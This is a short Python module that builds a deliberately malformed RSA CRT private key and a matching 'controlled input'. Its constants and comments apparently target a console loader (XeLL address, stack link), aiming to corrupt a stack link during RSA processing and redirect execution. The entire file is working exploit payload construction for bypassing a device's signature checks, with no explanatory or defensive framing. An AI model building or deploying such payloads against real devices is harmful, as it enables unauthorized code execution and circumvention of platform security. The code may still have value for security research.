"""Crafted RSA key and controlled input."""

import struct

IPTV_CQW = 36
IPTV_HALF_CQW = 18
XELL_ADDRESS = 0x1C040000
STACK_LINK = 0x0B5C
MASK64 = 0xFFFFFFFFFFFFFFFF


def build_controlled_input(stack_link):
    """Build the 18-qword little-endian controlled input."""
    out = bytearray(IPTV_HALF_CQW * 8)
    addend = 2
    for i in range(IPTV_HALF_CQW):
        high = stack_link if i == IPTV_HALF_CQW - 1 else 0
        comp = (~high) & MASK64
        total = comp + addend
        addend = int(total > MASK64)
        struct.pack_into("<Q", out, i * 8, total & MASK64)
    return bytes(out)


def build_private_key():
    """Build the crafted 2304-bit RSA CRT key."""
    half = IPTV_HALF_CQW
    top = 0x8000000000000000 | XELL_ADDRESS
    p = (1 << (64 * half)) - 1
    q = top * (1 << (64 * (half - 1))) + (1 << (64 * (half - 1))) - 1
    u = (1 << (64 * half)) - 2

    buf = bytearray(0x10 + IPTV_CQW * 8 + 5 * half * 8)
    struct.pack_into(">II", buf, 0, IPTV_CQW, 0)
    n_off = 0x10
    p_off = n_off + IPTV_CQW * 8
    q_off = p_off + half * 8
    dp_off = q_off + half * 8
    dq_off = dp_off + half * 8
    cr_off = dq_off + half * 8

    def put(off, words):
        for i, w in enumerate(words):
            struct.pack_into(">Q", buf, off + i * 8, w)

    put(n_off, [(p * q >> (64 * i)) & MASK64 for i in range(IPTV_CQW)])
    put(p_off, [MASK64] * half)
    put(q_off, [MASK64] * (half - 1) + [top])
    put(dp_off, [1] + [0] * (half - 1))
    put(dq_off, [0] * half)
    put(cr_off, [(u >> (64 * i)) & MASK64 for i in range(half)])
    return bytes(buf)


# Two 0x390-byte slots; zero-pad to 0x720 bytes.
PRIV_KEY = build_private_key()
PRIV_KEY += b"\x00" * (0x720 - len(PRIV_KEY))
# 18 crafted qwords + 14 zero qwords + 4 stack qwords = 36 qwords.
CONTROLLED_INPUT = build_controlled_input(STACK_LINK) + bytes(
    (IPTV_HALF_CQW - 4 + 4) * 8
)
